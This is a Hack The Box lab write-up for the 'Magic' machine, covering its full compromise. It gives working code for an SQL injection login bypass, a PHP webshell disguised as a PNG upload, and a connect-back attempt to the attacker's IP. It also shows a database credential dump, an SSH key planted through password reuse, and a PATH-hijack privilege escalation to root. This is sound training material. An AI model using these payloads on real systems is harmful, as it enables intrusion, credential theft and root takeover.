# Magic (HTB) — Medium

Target: `10.129.10.34`

## 1. Enumeration

Two open TCP ports:

- **22** — OpenSSH
- **80** — Apache/2.4.29 (Ubuntu)

The site is a simple image gallery with a login page (`/login.php`).

![[Pasted image 20260926004713.png]]
![[Pasted image 20260926010011.png]]

## 2. Foothold

### 2.1 SQL injection login bypass

The login form is vulnerable to SQL injection. Payloads like `' OR '1'='1` in
both fields (or `admin' -- -` as the username) bypass authentication and
redirect us to `/upload.php`.

```bash
curl -s -c cookies.txt -L \
  --data-urlencode "username=admin' -- -" \
  --data-urlencode "password=x" \
  http://10.129.10.34/login.php
# -> redirected to /upload.php
```

![[Pasted image 20260926012209.png]]

### 2.2 Upload restrictions

The upload page only accepts image files. Anything other than
`jpg`, `jpeg`, or `png` is rejected.

![[Pasted image 20260926012242.png]]

There are two checks in place:
1. **Extension check** — filename must contain an allowed image extension.
2. **Magic byte check** — the file content must start with valid image magic
   bytes (verified server-side, e.g. via `exif_imagetype`).

### 2.3 Bypassing the filters

Fuzzing the site reveals uploads are stored in **`/images/uploads`**.

The Apache directive `<FilesMatch ".+\.php">` is misconfigured — the regex has
**no `$` anchor**, so it matches any file *containing* `.php`, not only files
*ending* in `.php`. That means a file named `shell.php.png` is still handed to
the PHP handler and executed.

To also pass the magic-byte check, we prepend valid PNG magic bytes to a PHP
webshell:

```bash
# PNG magic bytes + PHP command-exec payload
printf '\x89PNG\r\n\x1a\n' > shell.php.png
cat >> shell.php.png <<'EOF'
<?php
if (isset($_GET['c'])) {
    system($_GET['c']);
}
?>
EOF
```

Upload it with the authenticated cookie:

```bash
curl -s -b cookies.txt \
  -F "image=@shell.php.png;type=image/png" \
  -F "submit=Upload Image" \
  http://10.129.10.34/upload.php
```

### 2.4 Command execution as www-data

The file lands in `/images/uploads/`. Hitting it with a command confirms RCE:

```bash
curl "http://10.129.10.34/images/uploads/shell.php.png?c=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

We have a foothold as **www-data**.

> Note: HTB runs a cron that periodically wipes `/images/uploads/`. If the
> shell returns 404, just re-authenticate via the SQLi bypass and re-upload it.

## 3. Reverse shell fails — egress filtering

Every reverse-shell payload (bash `/dev/tcp`, python3, multiple ports) failed
to connect back. Diagnosis through the webshell proved why:

```bash
# stderr is returned by the shell -> works
curl ".../shell.php.png?c=python3 -c 'import sys;sys.stderr.write(\"OK\")' 2>&1"   # OK

# connect to a dead LOCAL port -> instant ConnectionRefused (python + errors work)
curl ".../shell.php.png?c=python3 -c 'import socket;s=socket.socket();s.settimeout(3);s.connect((\"127.0.0.1\",9999))' 2>&1"
# ConnectionRefusedError: [Errno 111] Connection refused

# connect back to OUR VPN IP -> times out after full timeout, silence
curl ".../shell.php.png?c=python3 -c '...connect((\"10.98.0.2\",4444))...' 2>&1"
# timeout timed out, elapsed 6.0
```

The `timed out` on the connect-back (vs. instant refusal locally) confirms the
target's **outbound traffic to the VPN subnet is firewalled**. Reverse shells
are impossible on this box — we must use an *inbound* channel instead.

![[Pasted image 20260926151028.png]]

## 4. Getting an interactive shell

### 4.1 Recover credentials from the database

The DB config file exposes MySQL credentials:

```bash
curl ".../shell.php.png?c=cat /var/www/Magic/db.php5"
```

```php
private static $dbName         = 'Magic';
private static $dbHost         = 'localhost';
private static $dbUsername     = 'theseus';
private static $dbUserPassword = 'iamkingtheseus';
```

![[Pasted image 20260926144643.png]]

Only `mysqldump` is present (no `mysql` client), so dump the DB with it:

```bash
curl -G "http://10.129.10.34/images/uploads/shell.php.png" \
  --data-urlencode 'c=/usr/bin/mysqldump --no-tablespaces -u theseus -piamkingtheseus Magic'
```

The `login` table contains the web admin password in plaintext:

```
INSERT INTO `login` VALUES (1,'admin','Th3s3usW4sK1ng');
```

![[Pasted image 20260926144916.png]]

### 4.2 Password reuse -> theseus system user

`ssh theseus@...` with a password fails (`Permission denied (publickey)` —
password auth is disabled). But the `theseus` **system** user reuses the web
password `Th3s3usW4sK1ng`. `su` needs a TTY, so we allocate a PTY with python
through the webshell and plant our own SSH key.

Generate a keypair locally:

```bash
ssh-keygen -t rsa -f /tmp/magic_key -N ""
cat /tmp/magic_key.pub
```

PTY helper (`/tmp/plant.py`) — su as theseus, feed the password, install the
public key into `~/.ssh/authorized_keys`:

```python
import pty,os,time,select,sys
cmd = 'mkdir -p ~/.ssh && chmod 700 ~/.ssh && echo "<YOUR_PUBKEY>" >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys && echo PLANTED_OK'
pid,fd=pty.fork()
if pid==0:
    os.execv("/bin/su",["su","theseus","-c",cmd])
else:
    time.sleep(0.5)
    os.write(fd,b"Th3s3usW4sK1ng\n")
    while True:
        r,_,_=select.select([fd],[],[],3)
        if not r: break
        try: d=os.read(fd,4096)
        except OSError: break
        if not d: break
        sys.stdout.buffer.write(d); sys.stdout.buffer.flush()
```

Upload it (base64 to avoid quoting issues) and run it via the webshell:

```bash
B64=$(base64 -w0 /tmp/plant.py)
curl -G ".../shell.php.png" --data-urlencode "c=echo $B64 | base64 -d > /tmp/plant.py"
curl ".../shell.php.png?c=python3+/tmp/plant.py+2>%261"
# Password:
# PLANTED_OK   <- key installed, password confirmed valid for theseus
```

### 4.3 SSH in as theseus

Because SSH is an inbound connection, it bypasses the egress firewall entirely:

```bash
ssh -i /tmp/magic_key theseus@10.129.10.34
```

We now have a stable interactive shell as **theseus**.

## 5. User flag

```bash
cat ~/user.txt
```

## 6. Privilege escalation to root — PATH hijacking

### 6.1 Find the SUID binary

Enumerate SUID files with full details:

```bash
find / -perm -4000 -exec ls -l {} \; 2>/dev/null
```

One non-default entry stands out:

```
-rwsr-x--- 1 root users 22040 Oct 21  2019 /bin/sysinfo
```

It is **SUID root** and executable by the `users` group — which `theseus`
belongs to. So we can run it, and it runs as root.

### 6.2 Analyse it

Running `strings` on the binary reveals it invokes system utilities by
**bare name** (e.g. `cat`, `lshw`, `fdisk`, `lsblk`, `free`) instead of using
absolute paths like `/usr/bin/cat`.

![[Pasted image 20260926175640.png]]

Because the commands are called without a full path, the binary resolves them
using the `$PATH` environment variable — searching each directory in order
until it finds a match.

![[Pasted image 20260926180312.png]]

### 6.3 Hijack $PATH

If we prepend a writable directory such as `/tmp` to `$PATH` and drop a
malicious executable there named after one of the commands `sysinfo` calls,
`sysinfo` will find and execute *our* version — as root.

Create a malicious payload that makes a SUID-root copy of bash:

```bash
cd /tmp
cat > /tmp/fdisk <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
EOF
chmod +x /tmp/fdisk

# put /tmp at the front of PATH so our fdisk is found first
export PATH=/tmp:$PATH
```

![[Pasted image 20260926180421.png]]

### 6.4 Trigger and get root

```bash
/bin/sysinfo          # runs our /tmp/fdisk as root -> creates SUID /tmp/rootbash
/tmp/rootbash -p      # -p preserves euid=0
id                    # euid=0(root)
```

![[Pasted image 20260926180750.png]]
![[Pasted image 20260926180906.png]]

We are root.

## 7. Root flag

```bash
cat /root/root.txt
```

---

## Summary

| Stage    | Technique                                                                                                                                         |
| -------- | ------------------------------------------------------------------------------------------------------------------------------------------------- |
| Foothold | SQLi login bypass + double-extension (`.php.png`) upload with PNG magic bytes, abusing unanchored `<FilesMatch ".+\.php">`                        |
| Lateral  | DB creds in `db.php5` -> `mysqldump` recovers `Th3s3usW4sK1ng` -> password reuse for `theseus` -> plant SSH key (egress filtered, so inbound SSH) |
| Root     | SUID `/bin/sysinfo` calls binaries without absolute paths -> `$PATH` hijack                                                                       |